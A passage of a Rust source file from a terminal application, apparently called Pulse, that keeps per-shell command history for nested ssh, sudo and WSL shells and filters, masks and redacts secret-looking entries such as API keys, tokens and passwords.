//! r2-04 — the composer's Up arrow inside ssh, `sudo su`, WSL and every other
//! nested POSIX shell.
//!
//! WHY IT WAS MISSING. The composer covers the shell's prompt, so the Up
//! arrow is the composer's, not the shell's — and the composer walked only
//! the block records Pulse itself had seen in THIS terminal
//! (`ComposerState::recall_prev` over `BlockRec`s). Two things followed:
//!   - a fresh ssh tab (or a typed `ssh host`, or `sudo su`) had nothing of
//!     that shell's own history: the server's `~/.bash_history`, root's
//!     history, everything a plain terminal's Up arrow would have offered,
//!     was invisible — the shell was never asked;
//!   - the records of every shell the terminal ever ran were ONE list: Up in
//!     a remote root shell walked the local PowerShell commands (`ssh prod`,
//!     `dir`), and Up back at the PowerShell prompt walked root's Linux
//!     commands.
//!
//! WHAT THIS DOES. Each hooked bash/zsh reports, once, at the first prompt
//! after its hooks install, its own history tail and the world it lives in
//! (`user@host`) — `bootstrap::HIST_FN`, read-only, nothing typed. This
//! module keeps, per terminal: which shell is in front (the last shell whose
//! token-checked hook spoke), the world of every shell that reported one,
//! and each world's newest history tail. The GUI gets that view
//! (`D2C::ShellHistory`) and the composer scopes its walk to the front
//! shell's world, the shell's own history beneath what Pulse recorded.
//!
//! The view is kept in a private sidecar (`journals/<id>.rhist.json`, owner
//! and SYSTEM only — the same commands are already in the terminal's journal
//! and block records): a held session reattached after a Pulse update or a
//! reboot does not start a new shell, so the one-shot report never comes
//! again — without the sidecar its Up arrow would lose the shell's history
//! after every update.

use std::collections::{HashMap, HashSet};
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

use parking_lot::Mutex;
use uuid::Uuid;

use crate::protocol::{ShellHistView, D2C};

use super::{blocks, frame_bytes, privfile, Core};

/// The first protocol generation that decodes `D2C::ShellHistory`.
pub(crate) const PROTO_MIN: u32 = 17;
/// Newest entries kept per world.
pub(crate) const MAX_ENTRIES: usize = 400;
/// Worlds kept per terminal (the newest reports win).
const MAX_WORLDS: usize = 8;
/// Shell identities kept per terminal beyond the ones that still own a
/// record (`live`): the newest few, for shells that have not run anything
/// yet.
const KEEP_RECENT_IDENTS: usize = 8;
/// Hard bound on shell identities per terminal.
const MAX_IDENTS: usize = 64;
/// Longest command kept (the block records' own bound).
const MAX_CMD_CHARS: usize = 2000;
/// Longest `user@host` accepted.
const MAX_WORLD_CHARS: usize = 255;

/// One shell's `hist` report (`blocks::HookVerb::Hist`).
#[derive(Debug, Clone)]
pub(crate) struct HistIn {
    pub shell: String,
    pub user: String,
    pub host: String,
    pub list: String,
}

/// Every terminal's view; `None` until first use. A leaf lock: nothing else
/// is ever taken while it is held (the sidecar READ on a terminal's first
/// touch is the only I/O under it).
static STORE: Mutex<Option<HashMap<Uuid, ShellHistView>>> = Mutex::new(None);

/// The world a shell reported: `user@host`, or None when either half is
/// missing or not a plain printable name (it is shown nowhere, but it keys
/// what the Up arrow offers, so a garbled report must never merge worlds).
pub(crate) fn world_key(user: &str, host: &str) -> Option<String> {
    let (u, h) = (user.trim(), host.trim());
    let ok = |s: &str| !s.is_empty() && !s.chars().any(|c| c.is_control() || c == '@');
    let w = format!("{u}@{h}");
    (ok(u) && ok(h) && w.chars().count() <= MAX_WORLD_CHARS).then_some(w)
}

/// One listing line's entry head: `<spaces><number>` then `  ` (bash, zsh)
/// or `* ` (bash: an entry edited in place). Returns the number and the
/// command text after the head.
fn entry_head(line: &str) -> Option<(u64, &str)> {
    let t = line.trim_start_matches(' ');
    let digits = t.len() - t.trim_start_matches(|c: char| c.is_ascii_digit()).len();
    if digits == 0 || digits > 18 {
        return None;
    }
    let num = t[..digits].parse().ok()?;
    let rest = &t[digits..];
    let cmd = rest.strip_prefix("  ").or_else(|| rest.strip_prefix("* "))?;
    Some((num, cmd))
}

/// Parse a shell's numbered history listing into its commands, oldest
/// first, keeping only what can be recalled FAITHFULLY.
///
///   - bash numbers its listing consecutively, and a multi-line entry
///     (`lithist`) prints its continuation lines with no number: a line is a
///     new entry only when it carries exactly the next number. zsh's numbers
///     can skip (`hist_ignore_all_dups` removes old events), and `fc -l`
///     prints a newline inside an entry as the two characters `\n` — so zsh
///     entries are one line each, increasing;
///   - a multi-line entry is dropped (the composer's one-line-per-prompt
///     lane could not submit it as one command anyway), and so is a zsh
///     entry holding `\n` (`fc -l` writes a real newline and a typed `\n`
///     the same way: which one it was cannot be known);
///   - an entry that came through damaged (`blocks::hist_json_text` marks a
///     stray control byte as DEL and invalid UTF-8 as U+FFFD), a blank one,
///     an over-long one, and anything of Pulse's own plumbing (`__tc_*`,
///     `__pulse_*` — the hooks keep those out of history; this is the belt)
///     are dropped;
///   - r3-01: a secret-shaped entry (`looks_secret`) is dropped: a server's
///     root history routinely holds `export BINANCE_SECRET=…` or a
///     `curl -H 'Authorization: …'`, and nothing of it may reach this
///     Windows box's disk (the sidecar) or be offered back by Up/Ctrl-R;
///   - the newest `MAX_ENTRIES` are kept.
pub(crate) fn parse_listing(shell: &str, list: &str) -> Vec<String> {
    listing_entries(shell, list).0
}

/// `parse_listing`, and how many entries it withheld as secrets (for the
/// log — a count, never a byte of them).
fn listing_entries(shell: &str, list: &str) -> (Vec<String>, usize) {
    let consecutive = shell != "zsh";
    let list = list.strip_suffix('\n').unwrap_or(list);
    // (command, saw a continuation line)
    let mut items: Vec<(&str, bool)> = Vec::new();
    let mut prev: Option<u64> = None;
    for line in list.split('\n') {
        if let Some((num, cmd)) = entry_head(line) {
            let next = match prev {
                None => true,
                Some(p) if consecutive => p.checked_add(1) == Some(num),
                Some(p) => num > p,
            };
            if next {
                items.push((cmd, false));
                prev = Some(num);
                continue;
            }
        }
        // A continuation of the entry before it (a lead-in before the first
        // entry — the tail of an entry a cut listing lost — belongs to
        // nothing and is skipped).
        if let Some(last) = items.last_mut() {
            last.1 = true;
        }
    }
    let keep = |cmd: &str| {
        if cmd.trim().is_empty() || cmd.chars().count() > MAX_CMD_CHARS {
            return false;
        }
        if cmd.chars().any(|c| c.is_control() || c == '\u{fffd}') {
            return false;
        }
        // zsh's `fc -l` prints an inner newline as the two characters `\n`.
        if shell == "zsh" && cmd.contains("\\n") {
            return false;
        }
        !cmd.contains("__tc_") && !cmd.contains("__pulse_")
    };
    let mut secrets = 0usize;
    let mut out: Vec<String> = items
        .into_iter()
        .filter(|(c, multi)| !multi && keep(c))
        // r3-01: never a secret (`looks_secret`) — not in the sidecar, not
        // in the Up arrow, the ghost or Ctrl-R.
        .filter(|(c, _)| {
            let s = looks_secret(c);
            secrets += usize::from(s);
            !s
        })
        .map(|(c, _)| c.to_string())
        .collect();
    if out.len() > MAX_ENTRIES {
        out.drain(..out.len() - MAX_ENTRIES);
    }
    (out, secrets)
}

// ───────────────────────────── secrets (r3-01) ─────────────────────────────
//
// A server's shell history is where secrets get typed: `export
// BINANCE_SECRET=…` before starting a bot, a `curl -H 'Authorization:
// Bearer …'`, `mysql -pHunter2`, a `git clone https://user:token@…`. The
// shell keeps them in its own 0600 file on the server; Pulse must not copy
// them onto this machine's disk nor offer them back in the composer.
//
// `looks_secret` is deliberately biased: an entry is DROPPED on any secret
// shape, so the cost of a false positive is one command missing from the Up
// arrow (the shell's own Up still has it), and the cost of a false negative
// is a credential at rest. It looks for three kinds of evidence:
//   1. a secret-carrying marker anywhere (a PEM block, `pass:` (openssl), a
//      webhook or Telegram bot URL, credentials inside a URL) or a
//      credential header / JSON field with a literal value
//      (`Authorization: Bearer abc`, `X-MBX-APIKEY: abc`, `{"apiSecret":…}`);
//   2. a credential's own shape (`sk-…`, `ghp_…`, `AKIA…`, `xoxb-…`, a JWT,
//      a Telegram bot token, …) or a long random mixed-case word;
//   3. a secret-NAMED thing given a literal value: an assignment
//      (`export API_KEY=x`, `TOKEN=x ./bot`, `?apikey=x`, `-o password=x`),
//      an option (`--password x`, `--token=x`), or a known program's
//      password flag (`mysql -px`, `sshpass -p x`, `redis-cli -a x`,
//      `curl -u user:pw`, `… login -p x`, `echo pw | sudo -S`, …) — and any
//      assignment of a random-looking or 64-hex (a wallet key) value.
// A value that is only a reference (`$TOKEN`, `"${PW}"`, `$(pass show x)`)
// or a file path (`--password-file`, `-key server.key`) is not a secret.

/// Name components that mean "this holds a secret". `name` is an
/// identifier, an option's name or a query parameter, in any case, with `-`
/// or `_` between words.
fn secret_name(name: &str) -> bool {
    let n = name.trim_start_matches('-').to_ascii_uppercase().replace(['-', '.'], "_");
    let parts: Vec<&str> = n.split('_').filter(|p| !p.is_empty()).collect();
    let Some(last) = parts.last() else { return false };
    // The name of a secret's PLACE, kind or owner, not the secret:
    // `PASSWORD_FILE`, `--password-stdin`, `--token-file`, `--auth-type`,
    // `TOKEN_URL`, `AWS_ACCESS_KEY_ID` (its value is checked by shape).
    const NOT_THE_SECRET: [&str; 20] = [
        "FILE", "FILES", "PATH", "DIR", "STDIN", "FD", "CMD", "COMMAND", "ENV", "PROMPT", "TYPE", "MODE", "METHOD", "URL",
        "URI", "ENDPOINT", "HOST", "PORT", "USER", "ID",
    ];
    if parts.len() > 1 && (NOT_THE_SECRET.contains(last) || *last == "USERNAME" || *last == "NAME") {
        return false;
    }
    if n == "PWD" || n == "OLDPWD" {
        return false;
    }
    const NOT_A_PASS: [&str; 6] = ["BYPASS", "COMPASS", "MULTIPASS", "ONEPASS", "TWOPASS", "SINGLEPASS"];
    const KEYS: [&str; 11] =
        ["API", "PRIV", "PRIVATE", "ACCESS", "AUTH", "MASTER", "SIGNING", "ENCRYPTION", "HMAC", "LICENSE", "CLIENT"];
    let multi = parts.len() > 1;
    parts.iter().any(|p| {
        p.contains("SECRET")
            || (p.contains("TOKEN") && !p.ends_with("TOKENS") && !p.contains("TOKENIZ"))
            || p.contains("PASSW")
            || p.contains("PASSPHRASE")
            || (p.ends_with("PASS") && !NOT_A_PASS.contains(p))
            || (multi && (*p == "PWD" || *p == "PW" || *p == "PK"))
            || *p == "KEY"
            || (p.ends_with("KEY") && KEYS.iter().any(|k| p.len() == k.len() + 3 && p.starts_with(k)))
            || *p == "AUTH"
            || p.starts_with("AUTHORIZ")
            || p.contains("CREDENTIAL")
            || p.contains("COOKIE")
            || p.contains("BEARER")
            || p.contains("MNEMONIC")
            || p.contains("WEBHOOK")
            || *p == "DSN"
    }) || (parts.contains(&"SEED") && parts.contains(&"PHRASE"))
}

/// One layer of matching quotes (or a lone leading/trailing one: a word of
/// a quoted phrase) off a word.
fn unquote(w: &str) -> &str {
    let w = w.trim_start_matches(['(', '{']).trim_end_matches([';', ')', '}']);
    let w = w.strip_prefix(['\'', '"']).unwrap_or(w);
    w.strip_suffix(['\'', '"']).unwrap_or(w)
}

/// A value that is (or could be) a secret itself: not empty, not a
/// reference to one (`$TOKEN`, `${PW}`, `$(pass show x)`, a backquote), and
/// not a path to one.
fn literal_value(v: &str) -> bool {
    let v = unquote(v);
    // (`•••` is `mask_secrets`' own mask: what it already hid.)
    if v.is_empty() || v.starts_with('$') || v.starts_with('`') || v.starts_with(MASK) {
        return false;
    }
    let lower = v.to_ascii_lowercase();
    let path = v.starts_with('/') || v.starts_with("~/") || v.starts_with("./") || v.starts_with("../");
    const FILE_EXT: [&str; 17] = [
        ".pem", ".key", ".crt", ".cer", ".p12", ".pfx", ".json", ".txt", ".env", ".gpg", ".asc", ".yaml", ".yml",
        ".conf", ".cfg", ".ini", ".pub",
    ];
    !path && !FILE_EXT.iter().any(|e| lower.ends_with(e))
}

/// A value that LOOKS random enough to be a credential whatever its name:
/// 20+ characters of a key alphabet with upper case, lower case and digits
/// all present (a hex hash, a version, a word, a path all fail).
fn random_value(v: &str) -> bool {
    let v = unquote(v);
    v.len() >= 20
        && !v.starts_with('-')
        && v.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '+' | '=' | '.'))
        && v.chars().any(|c| c.is_ascii_uppercase())
        && v.chars().any(|c| c.is_ascii_lowercase())
        && v.chars().any(|c| c.is_ascii_digit())
}

/// A 256-bit hex key (an exchange secret, a wallet's private key), `0x` or
/// not.
fn hex_key(v: &str) -> bool {
    let v = unquote(v);
    let v = v.strip_prefix("0x").unwrap_or(v);
    v.len() >= 64 && v.bytes().all(|c| c.is_ascii_hexdigit())
}

fn key_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_' || c == b'-'
}

/// Length of the run of `ok` bytes at the start of `s`.
fn run(s: &[u8], ok: impl Fn(u8) -> bool) -> usize {
    s.iter().take_while(|&&c| ok(c)).count()
}

/// Every position of `pat` in `s` that starts a word (the byte before it is
/// not alphanumeric).
fn word_starts<'a>(s: &'a str, pat: &'a str) -> impl Iterator<Item = usize> + 'a {
    s.match_indices(pat).map(|(i, _)| i).filter(move |&i| i == 0 || !s.as_bytes()[i - 1].is_ascii_alphanumeric())
}

/// A credential's own shape, anywhere in the command.
fn has_key_shape(cmd: &str) -> bool {
    let b = cmd.as_bytes();
    // (prefix, minimum run of key characters after it)
    const SHAPES: [(&str, usize); 25] = [
        ("sk-", 20),
        ("sk_live_", 16),
        ("sk_test_", 16),
        ("rk_live_", 16),
        ("ghp_", 30),
        ("gho_", 30),
        ("ghu_", 30),
        ("ghs_", 30),
        ("ghr_", 30),
        ("github_pat_", 20),
        ("glpat-", 20),
        ("xoxb-", 10),
        ("xoxp-", 10),
        ("xoxa-", 10),
        ("xoxs-", 10),
        ("xoxr-", 10),
        ("AKIA", 16),
        ("ASIA", 16),
        ("AIza", 30),
        ("hf_", 30),
        ("npm_", 30),
        ("pypi-", 30),
        ("dop_v1_", 40),
        ("hvs.", 20),
        ("hvb.", 20),
    ];
    for (pre, min) in SHAPES {
        if word_starts(cmd, pre).any(|i| run(&b[i + pre.len()..], key_char) >= min) {
            return true;
        }
    }
    // A JWT: `eyJ…` `.` `eyJ…`.
    if word_starts(cmd, "eyJ").any(|i| {
        let n = run(&b[i..], key_char);
        n >= 10 && b[i + n..].starts_with(b".eyJ")
    }) {
        return true;
    }
    // A Telegram bot token: `<6-12 digits>:<30+ key characters>`.
    for (i, _) in cmd.match_indices(':') {
        let digits = b[..i].iter().rev().take_while(|c| c.is_ascii_digit()).count();
        let starts_word = i == digits || !b[i - digits - 1].is_ascii_alphanumeric();
        if (6..=12).contains(&digits) && starts_word && run(&b[i + 1..], key_char) >= 30 {
            return true;
        }
    }
    // Credentials inside a URL: `scheme://user:password@host`, or a token
    // standing in as the user (`https://ghp_…@github.com`).
    for (i, _) in cmd.match_indices("://") {
        let rest = &cmd[i + 3..];
        let end = rest.find(|c: char| c.is_whitespace() || matches!(c, '/' | '"' | '\'' | '?' | '#')).unwrap_or(rest.len());
        let authority = &rest[..end];
        if let Some(at) = authority.rfind('@') {
            let userinfo = &authority[..at];
            let pass = userinfo.split_once(':').map(|(_, p)| p);
            if pass.is_some_and(|p| !p.is_empty() && !p.starts_with('$')) || userinfo.len() >= 20 {
                return true;
            }
        }
    }
    false
}

/// A `Name: value` whose name is a credential's and whose value is a
/// literal: a header (`Authorization: Bearer abc`, `X-MBX-APIKEY: abc`,
/// `OK-ACCESS-PASSPHRASE: x`, `Cookie: s=abc` — never `Authorization:
/// Bearer $TOKEN`) or a JSON field (`{"apiSecret":"x"}`, escaped or not).
fn has_secret_field(cmd: &str) -> bool {
    let b = cmd.as_bytes();
    cmd.match_indices(':').any(|(i, _)| {
        // A header: the name runs back to a non-name byte.
        let start = b[..i]
            .iter()
            .rposition(|&c| !(c.is_ascii_alphanumeric() || c == b'-' || c == b'_'))
            .map_or(0, |p| p + 1);
        let name = &cmd[start..i];
        let lname = name.to_ascii_lowercase();
        if !name.is_empty() && (lname.ends_with("authorization") || lname == "cookie" || secret_name(name)) {
            let mut v = cmd[i + 1..].trim_start();
            if let Some((scheme, rest)) = v.split_once(' ') {
                const SCHEMES: [&str; 7] = ["bearer", "basic", "token", "apikey", "digest", "hmac", "bot"];
                if SCHEMES.contains(&scheme.to_ascii_lowercase().as_str()) {
                    v = rest.trim_start();
                }
            }
            let val = v.split(|c: char| c.is_whitespace() || c == '\'' || c == '"').next().unwrap_or("");
            // (A literal: not `$TOKEN`, and not a path — `-v /srv/secrets:/run/secrets`.)
            if literal_value(val) {
                return true;
            }
        }
        // A JSON field: `"name"` (or `\"name\"`) then a string value.
        let before = cmd[..i].trim_end();
        let Some(q) = before.chars().last().filter(|c| *c == '"' || *c == '\'') else { return false };
        let inner = before[..before.len() - 1].trim_end_matches('\\');
        let Some(open) = inner.rfind(q) else { return false };
        let name = &inner[open + 1..];
        let after = cmd[i + 1..].trim_start().trim_start_matches('\\');
        let Some(rest) = after.strip_prefix(['"', '\'']) else { return false };
        let val = &rest[..rest.find(['"', '\'', '\\']).unwrap_or(rest.len())];
        secret_name(name) && literal_value(val)
    })
}

/// Does this history entry carry a secret? See the section comment.
pub(crate) fn looks_secret(cmd: &str) -> bool {
    let lower = cmd.to_ascii_lowercase();
    // 1. Markers: a PEM block, an npm auth token, an openssl `pass:`, a URL
    //    that IS a credential; a credential header or JSON field.
    const MARKERS: [&str; 5] =
        ["-----begin", "_authtoken", "hooks.slack.com/services/", "/api/webhooks/", "api.telegram.org/bot"];
    if MARKERS.iter().any(|m| lower.contains(m)) {
        return true;
    }
    if word_starts(&lower, "pass:").next().is_some() || has_secret_field(cmd) {
        return true;
    }
    // 2. A credential's own shape.
    if has_key_shape(cmd) {
        return true;
    }
    // 3. Words (a pipe or `;` separates words even unspaced: `echo pw|sudo -S`).
    let spaced = cmd.replace('|', " | ").replace(';', " ; ");
    let words: Vec<&str> = spaced.split_whitespace().collect();
    // Each word as a program name (its basename), for "is X run here".
    let progs: Vec<String> = words
        .iter()
        .map(|w| unquote(w).rsplit('/').next().unwrap_or("").to_ascii_lowercase())
        .collect();
    let has_prog = |names: &[&str]| progs.iter().any(|p| names.contains(&p.as_str()));
    let operator = |w: &str| matches!(w, "|" | "||" | "&&" | ";" | ">" | ">>" | "<" | "&");
    // `flag` given a value `ok` accepts: attached (`-pVALUE`), `--flag=VALUE`,
    // or as the next word.
    let flag_value = |flag: &str, ok: &dyn Fn(&str) -> bool| {
        words.iter().enumerate().any(|(i, w)| match unquote(w).strip_prefix(flag) {
            Some("") => words.get(i + 1).is_some_and(|n| !operator(n) && literal_value(n) && ok(unquote(n))),
            Some(v) if flag.starts_with("--") => v.strip_prefix('=').is_some_and(|v| literal_value(v) && ok(v)),
            Some(v) => !w.starts_with("--") && literal_value(v) && ok(v),
            None => false,
        })
    };
    let any = |_: &str| true;
    let config_verb = progs.iter().any(|p| matches!(p.as_str(), "set" | "config" | "configure"));
    for (i, w) in words.iter().enumerate() {
        let t = unquote(w);
        // A long random word: an API key pasted as an argument.
        if t.len() >= 32 && t.bytes().all(key_char) && random_value(t) {
            return true;
        }
        // Every `name=value` in the word (`export A=x`, `A=x ./bot`,
        // `?apikey=x&…`, `-o user=u,password=x`, `--token=x`,
        // `--from-literal=password=x`).
        let tb = t.as_bytes();
        for (j, _) in t.match_indices('=') {
            let start = tb[..j].iter().rposition(|&c| !(c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-' | b'.'))).map_or(0, |p| p + 1);
            let name = &t[start..j];
            let value = &t[j + 1..];
            let value = &value[..value.find([',', '&', ';']).unwrap_or(value.len())];
            if name.trim_start_matches('-').is_empty() {
                continue;
            }
            if (secret_name(name) && literal_value(value)) || random_value(value) || hex_key(value) {
                return true;
            }
        }
        // A secret-named option, its value the next word (`--password
        // hunter2`, `-token x`) — and, under a config verb, a secret-named
        // key and its value (`aws configure set aws_secret_access_key x`,
        // `git config user.password x`). Single-letter flags mean different
        // things to every program: those are judged per program below.
        let long = t.starts_with("--") || (t.starts_with('-') && t.len() > 2 && t.as_bytes()[1].is_ascii_alphabetic());
        let setting = config_verb && !t.starts_with('-') && t.bytes().any(|c| c == b'_' || c == b'.');
        if (long || setting) && !t.contains('=') && secret_name(t) {
            if let Some(n) = words.get(i + 1) {
                if !n.starts_with('-') && !operator(n) && literal_value(n) {
                    return true;
                }
            }
        }
    }
    // `gh secret set X --body v`, `docker secret create`, `fly secrets set`:
    // what follows is a secret.
    if has_prog(&["secret", "secrets"]) && has_prog(&["set", "create", "put", "add"]) {
        return true;
    }
    // Known programs' password flags. `mysql -pHunter2` (a bare `-p`
    // prompts, and the word after it is the database).
    if progs.iter().any(|p| p.starts_with("mysql") || p.starts_with("mariadb"))
        && words.iter().any(|w| {
            unquote(w).strip_prefix("-p").is_some_and(|v| !v.is_empty() && !v.starts_with('-') && literal_value(v))
        })
    {
        return true;
    }
    let mongo = progs.iter().any(|p| p.starts_with("mongo"));
    // `docker login -p x`, `oc login -p x`, `az login -p x`, …
    let login = has_prog(&["login"]);
    if ((has_prog(&["sshpass", "7z", "7za", "7zz", "7zr"]) || mongo || login) && flag_value("-p", &any))
        || (has_prog(&["zip", "unzip", "zipcloak"]) && flag_value("-P", &any))
        || (has_prog(&["redis-cli"]) && flag_value("-a", &any))
        || (has_prog(&["ssh-keygen"]) && (flag_value("-N", &any) || flag_value("-P", &any)))
    {
        return true;
    }
    // `curl -u user:pw`, `--user user:pw`; `smbclient -U user%pw`.
    let user_pass = |sep: char| move |v: &str| v.split_once(sep).is_some_and(|(_, p)| !p.is_empty() && !p.starts_with('$'));
    let colon = user_pass(':');
    // (`curl -b 'session=abc'`: a cookie given inline, not a cookie file.)
    if has_prog(&["curl", "wget", "http", "https", "xh"])
        && (["-u", "-U", "--user", "--proxy-user"].iter().any(|f| flag_value(f, &colon))
            || flag_value("-b", &|v: &str| v.contains('=')))
    {
        return true;
    }
    if has_prog(&["smbclient", "rpcclient", "smbmap", "smbcacls"]) && flag_value("-U", &user_pass('%')) {
        return true;
    }
    // `htpasswd -b file user pw` (batch mode takes the password).
    if has_prog(&["htpasswd"]) && words.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('b')) {
        return true;
    }
    // A literal piped into a program that reads a password from stdin:
    // `echo pw | sudo -S`, `echo u:pw | chpasswd`, `printf pw | passwd
    // --stdin u`, `echo pw | docker login --password-stdin`.
    let echoed_literal = words.iter().enumerate().any(|(i, _)| {
        matches!(progs[i].as_str(), "echo" | "printf")
            && words[i + 1..]
                .iter()
                .take_while(|n| !operator(n))
                .find(|n| !n.starts_with('-'))
                .is_some_and(|n| literal_value(n))
    });
    let reads_password = has_prog(&["chpasswd"])
        || (has_prog(&["sudo"]) && words.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('S')))
        || (has_prog(&["passwd"]) && words.contains(&"--stdin"))
        || words.iter().any(|w| matches!(unquote(w), "--password-stdin" | "--passphrase-fd"));
    cmd.contains('|') && echoed_literal && reads_password
}

/// What a masked value reads as on screen.
pub(crate) const MASK: &str = "\u{2022}\u{2022}\u{2022}";

/// Final-B: `cmd` with its secret VALUES masked, for display on chrome that
/// stays on screen (the sidebar, a card, a tooltip): `API_SECRET=•••
/// ./bot`, `deploy --password •••`, a key-shaped word → `•••`. The names
/// stay so the line still says what ran. Whatever `looks_secret` still
/// flags after that (a header, `mysql -pX`, `echo pw | sudo -S`) keeps only
/// the program word: `curl •••`.
pub(crate) fn mask_secrets(cmd: &str) -> String {
    let mut out: Vec<String> = Vec::new();
    let mut mask_next = false;
    for w in cmd.split(' ') {
        let t = unquote(w);
        if mask_next && !w.is_empty() {
            mask_next = false;
            if !w.starts_with('-') && literal_value(w) {
                out.push(MASK.into());
                continue;
            }
        }
        // A secret-named option whose value is the next word.
        let long = t.starts_with("--") || (t.starts_with('-') && t.len() > 2 && t.as_bytes()[1].is_ascii_alphabetic());
        if long && !t.contains('=') && secret_name(t) {
            mask_next = true;
            out.push(w.into());
            continue;
        }
        // A key-shaped or random word on its own.
        if has_key_shape(t) || (!t.contains('=') && (random_value(t) || hex_key(t))) {
            out.push(MASK.into());
            continue;
        }
        out.push(mask_assignments(w));
    }
    let masked = out.join(" ");
    if !looks_secret(&masked) {
        return masked;
    }
    match cmd.split_whitespace().next() {
        Some(prog) if !looks_secret(prog) => format!("{prog} {MASK}"),
        _ => MASK.into(),
    }
}

/// Every secret `name=value` in one word with its value masked (the value
/// runs to the next `,`, `&` or `;`, or a closing quote).
fn mask_assignments(w: &str) -> String {
    let b = w.as_bytes();
    let mut out = String::with_capacity(w.len());
    let mut from = 0;
    for (j, _) in w.match_indices('=') {
        if j < from {
            continue;
        }
        let start = b[..j]
            .iter()
            .rposition(|&c| !(c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-' | b'.')))
            .map_or(0, |p| p + 1);
        let name = &w[start..j];
        // (An opening quote stays: `PW="x"` → `PW="•••"`.)
        let q = usize::from(w[j + 1..].starts_with(['"', '\'']));
        let rest = &w[j + 1 + q..];
        let end = rest.find([',', '&', ';', '"', '\'']).unwrap_or(rest.len());
        let value = &rest[..end];
        if name.trim_start_matches('-').is_empty() || value.is_empty() {
            continue;
        }
        if (secret_name(name) && literal_value(value)) || random_value(value) || hex_key(value) {
            out.push_str(&w[from..=j + q]);
            out.push_str(MASK);
            from = j + 1 + q + end;
        }
    }
    out.push_str(&w[from..]);
    out
}

/// r3-01: the `hist` report's payload, kept out of everything Pulse writes
/// or forwards. The report rides the terminal's output stream as an OSC
/// (`ESC ] 7717 ; <token> ; hist ; <hex(json)> BEL|ST`), and the stream is
/// journaled to disk and fanned out to every client as it is — so the
/// shell's whole history tail (secrets the listing filter above drops
/// included) sat in `journals/<id>.log` in plain hex.
///
/// This overwrites the payload's hex digits with `0`, in place, AFTER the
/// block scan has parsed the original (the history reaches
/// `parse_listing` intact) and BEFORE the bytes are parsed into the mirror,
/// journaled or sent: the same LENGTH, so every journal offset (block
/// records, anchors, holder seams) stays exactly where it was. A redacted
/// payload decodes to NULs — not JSON — so a journal replay or a client's
/// own scan of it yields no `hist` at all.
///
/// A streaming matcher, independent of the block scanner's OSC parser but
/// stricter where it matters: it needs no terminator to start redacting
/// (a payload is cut across reads and batches long before its BEL arrives)
/// and it redacts to the end of the hex run whatever the body cap says.
#[derive(Default)]
pub(crate) struct HistRedactor {
    st: Redact,
}

#[derive(Default, Clone, Copy, PartialEq, Debug)]
enum Redact {
    #[default]
    Ground,
    /// Saw ESC.
    Esc,
    /// Matched this much of `7717;` after `ESC ]`.
    Intro(u8),
    /// In the token (this many bytes of it so far).
    Token(u16),
    /// Matched this much of `hist;` after the token's `;`.
    Verb(u8),
    /// Inside the hex payload.
    Payload,
}

const R_INTRO: &[u8] = b"7717;";
const R_VERB: &[u8] = b"hist;";
/// A real token is 16 hex characters; anything up to this long is matched.
const R_MAX_TOKEN: u16 = 256;

impl HistRedactor {
    /// Redact `data` (the next bytes of the stream) in place; returns how
    /// many payload bytes were overwritten.
    pub(crate) fn redact(&mut self, data: &mut [u8]) -> usize {
        let mut n = 0;
        let mut i = 0;
        while i < data.len() {
            let b = data[i];
            // A mismatch drops to Ground WITHOUT consuming the byte: it may
            // be the ESC that opens the next sequence.
            self.st = match self.st {
                Redact::Ground => match memchr::memchr(0x1b, &data[i..]) {
                    Some(off) => {
                        i += off + 1;
                        Redact::Esc
                    }
                    None => return n,
                },
                Redact::Esc if b == b']' => {
                    i += 1;
                    Redact::Intro(0)
                }
                Redact::Intro(k) if b == R_INTRO[k as usize] => {
                    i += 1;
                    if k as usize + 1 == R_INTRO.len() { Redact::Token(0) } else { Redact::Intro(k + 1) }
                }
                Redact::Token(t) if b == b';' && t > 0 => {
                    i += 1;
                    Redact::Verb(0)
                }
                Redact::Token(t) if !matches!(b, b';' | 0x07 | 0x1b) && t < R_MAX_TOKEN => {
                    i += 1;
                    Redact::Token(t + 1)
                }
                Redact::Verb(k) if b == R_VERB[k as usize] => {
                    i += 1;
                    if k as usize + 1 == R_VERB.len() { Redact::Payload } else { Redact::Verb(k + 1) }
                }
                Redact::Payload if b.is_ascii_hexdigit() => {
                    data[i] = b'0';
                    n += 1;
                    i += 1;
                    Redact::Payload
                }
                _ => Redact::Ground,
            };
        }
        n
    }
}

/// Apply one token-checked hook to `view`: `shell` (its id) spoke, at a
/// nested depth or not, maybe with its history report. `live` = the shell
/// ids that still own a block record (prunes identities nothing needs).
/// Returns whether the view changed.
fn apply(
    view: &mut ShellHistView,
    shell: u64,
    nested: bool,
    hist: Option<&HistIn>,
    live: Option<&HashSet<u64>>,
) -> bool {
    let mut changed = false;
    if shell != 0 && (view.front != shell || view.front_nested != nested) {
        view.front = shell;
        view.front_nested = nested;
        changed = true;
    }
    let Some(h) = hist else { return changed };
    let Some(world) = world_key(&h.user, &h.host) else { return changed };
    if shell == 0 {
        return changed;
    }
    let entries = parse_listing(&h.shell, &h.list);
    view.idents.retain(|(s, _)| *s != shell);
    view.idents.push((shell, world.clone()));
    if let Some(live) = live {
        let n = view.idents.len();
        let front = view.front;
        let mut i = 0usize;
        view.idents.retain(|(s, _)| {
            let recent = i + KEEP_RECENT_IDENTS >= n;
            i += 1;
            recent || *s == front || live.contains(s)
        });
    }
    if view.idents.len() > MAX_IDENTS {
        let cut = view.idents.len() - MAX_IDENTS;
        view.idents.drain(..cut);
    }
    view.worlds.retain(|(w, _)| *w != world);
    view.worlds.push((world, entries));
    if view.worlds.len() > MAX_WORLDS {
        let cut = view.worlds.len() - MAX_WORLDS;
        view.worlds.drain(..cut);
    }
    true
}

/// Record one token-checked hook of terminal `id`. Returns the whole view
/// when it changed AND is worth sending: a terminal none of whose shells
/// ever reported a world (PowerShell, cmd) keeps its front in memory only —
/// nothing is sent or written for it, and its Up arrow stays exactly the
/// unscoped walk it always was.
pub(crate) fn on_hook(
    id: Uuid,
    shell: u64,
    nested: bool,
    hist: Option<&HistIn>,
    live: Option<&HashSet<u64>>,
) -> Option<ShellHistView> {
    let (out, seq) = {
        let mut g = STORE.lock();
        let map = g.get_or_insert_with(HashMap::new);
        let view = map.entry(id).or_insert_with(|| load(id));
        if !apply(view, shell, nested, hist, live) || view.idents.is_empty() {
